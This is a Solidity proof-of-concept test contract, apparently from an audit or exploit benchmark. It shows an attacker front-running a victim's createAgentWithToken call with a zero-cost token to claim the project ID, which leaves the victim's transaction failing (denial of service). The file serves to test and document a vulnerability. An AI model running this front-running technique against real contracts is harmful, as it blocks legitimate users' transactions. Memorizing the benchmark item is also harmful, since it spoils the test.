// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_295_L06_r1 is ExhibitHarness {
    address constant VICTIM = address(0xB0B);
    address constant ATTACKER = address(0xA11CE1);
    bytes32 constant PID_BEFORE = keccak256("pid_before");
    bytes32 constant PID_TARGET = keccak256("pid_target");
    MockERC20 freeToken;

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        freeToken = new MockERC20();
        blueprint.addPaymentAddress(address(freeToken));
        blueprint.setCreateAgentTokenCost(address(freeToken), 0);

        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _victim(VICTIM);
        _attacker(ATTACKER);
        _measureToken(address(mockToken));

        _setup();

        bytes memory dataBefore = abi.encodeWithSignature(
            "createAgentWithToken(bytes32,string,address,string,address)",
            PID_BEFORE, "proposal", address(0), "server", address(mockToken)
        );
        vm.prank(VICTIM);
        bool okBefore = _probe("agentCreate", address(blueprint), dataBefore);

        vm.prank(ATTACKER);
        blueprint.createAgentWithToken(PID_TARGET, "proposal", address(0), "server", address(freeToken));

        bytes memory dataAfter = abi.encodeWithSignature(
            "createAgentWithToken(bytes32,string,address,string,address)",
            PID_TARGET, "proposal", address(0), "server", address(mockToken)
        );
        vm.prank(VICTIM);
        bool okAfter = _probe("agentCreate", address(blueprint), dataAfter);

        assertTrue(okBefore, "before probe failed");
        assertFalse(okAfter, "after probe succeeded - no DoS");
    }
}
